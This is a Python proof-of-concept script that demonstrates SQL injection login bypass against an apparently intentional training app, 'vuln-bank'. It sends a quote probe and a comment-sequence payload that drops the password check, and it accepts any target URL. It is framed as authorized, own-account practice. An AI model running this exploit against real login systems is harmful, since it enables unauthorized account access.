#!/usr/bin/env python3
"""
sqli_login.py — demonstrate SQL injection auth bypass on the vuln-bank /login endpoint.

Ethical design: this PoC bypasses the *password check* for an account you name
(use your OWN test account). It does NOT use an `OR 1=1` style payload that would
log you in as the first row in the table (typically admin) — because on a shared
training host that means accessing someone else's account.

It runs three steps:
  1. baseline  — your username + a deliberately wrong password (expect failure)
  2. probe     — a single quote in username (expect a SQL error = injectable)
  3. bypass    — username + comment sequence to drop the AND password check

Authorized use only: your own local instance or a sanctioned training target.

Usage:
    python3 sqli_login.py --base https://vulnbank.org --username sj_test_xxxx
"""
import argparse
import json
import sys
import urllib.request
import urllib.error

UA = "OffSec-Portfolio-Recon/1.0 (educational; vuln-bank training)"


def login(base, username, password, timeout):
    data = json.dumps({"username": username, "password": password}).encode()
    req = urllib.request.Request(
        base.rstrip("/") + "/login", data=data, method="POST",
        headers={"Content-Type": "application/json", "User-Agent": UA},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}


def show(label, status, body):
    tok = body.get("token")
    msg = body.get("message") or body.get("error", "")
    print(f"[{label}] HTTP {status} | {str(msg)[:90]}")
    if tok:
        print(f"         -> token issued (auth bypassed): {tok[:32]}...")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--base", required=True)
    ap.add_argument("--username", required=True, help="YOUR OWN test account username")
    ap.add_argument("--timeout", type=float, default=25.0)
    args = ap.parse_args()
    u = args.username

    print("1) baseline — correct username, wrong password")
    show("baseline", *login(args.base, u, "definitely_wrong_pw", args.timeout))

    print("\n2) probe — single quote to detect injection")
    show("probe", *login(args.base, u + "'", "x", args.timeout))

    print("\n3) bypass — comment out the password check (own account only)")
    status, body = login(args.base, u + "'-- -", "ignored", args.timeout)
    show("bypass", status, body)

    ok = bool(body.get("token"))
    print("\nRESULT:", "VULNERABLE — password check bypassed" if ok else "not bypassed")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
